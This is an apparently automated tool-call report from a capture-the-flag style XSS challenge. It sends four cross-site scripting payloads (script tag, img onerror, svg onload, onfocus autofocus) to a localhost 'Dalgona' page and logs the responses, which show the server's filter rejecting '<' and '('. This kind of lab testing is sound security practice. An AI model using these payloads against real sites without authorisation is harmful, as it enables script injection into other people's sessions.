# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-4-1
- **Identifier**: xss_payload_individual_test
- **Call ID**: 3ENvmlZEUZNquaJBwc9RKnHnf3j

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32808
concurrent: 4
delay-seconds: 0
https: auto
keyword: flag
max-body-size: 4096
method: GET
paths: |-
    /page?name=%22%3E%3Cscript%3Ealert('XSS')%3C/script%3E
    /page?name=%22%3E%3Cimg%20src=x%20onerror=alert('XSS')%3E
    /page?name=%3Csvg/onload=alert('XSS')%3E
    /page?name=%22%20onfocus=alert('XSS')%20autofocus=%22
redirect-times: 3
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 4
[info] Concurrency: 4, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [2/4] /page?name=%22%3E%3Cimg%20src=x%20onerror=alert('XSS')%3E -> Status: 200, Size: 817 bytes
[info] [4/4] /page?name=%22%20onfocus=alert('XSS')%20autofocus=%22 -> Status: 200, Size: 817 bytes
[info] [1/4] /page?name=%22%3E%3Cscript%3Ealert('XSS')%3C/script%3E -> Status: 200, Size: 817 bytes
[info] [3/4] /page?name=%3Csvg/onload=alert('XSS')%3E -> Status: 200, Size: 817 bytes
[info] === Batch Request Summary ===
[info] Total: 4, Success: 4, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-285477722.txt
[info] === Batch HTTP Request Results ===
Total Requests: 4
Successful: 4
Filtered: 0
Errors: 0

--- Request #2 ---
Path: /page?name=%22%3E%3Cimg%20src=x%20onerror=alert('XSS')%3E
Status: 200
Size: 817 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 29 May 2026 05:20:02 GMT
Content-Length: 817


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss20.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: '<'</div>
                    
                    <input type=text name=name placeholder="Enter your name..." ><img src="">
                </form>
            </div>
        </div>
    </html>


--- Request #4 ---
Path: /page?name=%22%20onfocus=alert('XSS')%20autofocus=%22
Status: 200
Size: 817 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 29 May 2026 05:20:02 GMT
Content-Length: 817


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss20.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: '('</div>
                    
                    <input type=text name=name placeholder="Enter your name..." ><img src="">
                </form>
            </div>
        </div>
    </html>


--- Request #1 ---
Path: /page?name=%22%3E%3Cscript%3Ealert('XSS')%3C/script%3E
Status: 200
Size: 817 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 29 May 2026 05:20:02 GMT
Content-Length: 817


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss20.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: '<'</div>
                    
                    <input type=text name=name placeholder="Enter your name..." ><img src="">
                </form>
            </div>
        </div>
    </html>


--- Request #3 ---
Path: /page?name=%3Csvg/onload=alert('XSS')%3E
Status: 200
Size: 817 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 29 May 2026 05:20:02 GMT
Content-Length: 817


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss20.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: '<'</div>
                    
                    <input type=text name=name placeholder="Enter your name..." ><img src="">
                </form>
            </div>
        </div>
    </html>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 2      /page?name=%22%3E%3Cimg%20src=x%20onerror=ale...   200      817       
[info] 4      /page?name=%22%20onfocus=alert('XSS')%20autof...   200      817       
[info] 1      /page?name=%22%3E%3Cscript%3Ealert('XSS')%3C/...   200      817       
[info] 3      /page?name=%3Csvg/onload=alert('XSS')%3E           200      817       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
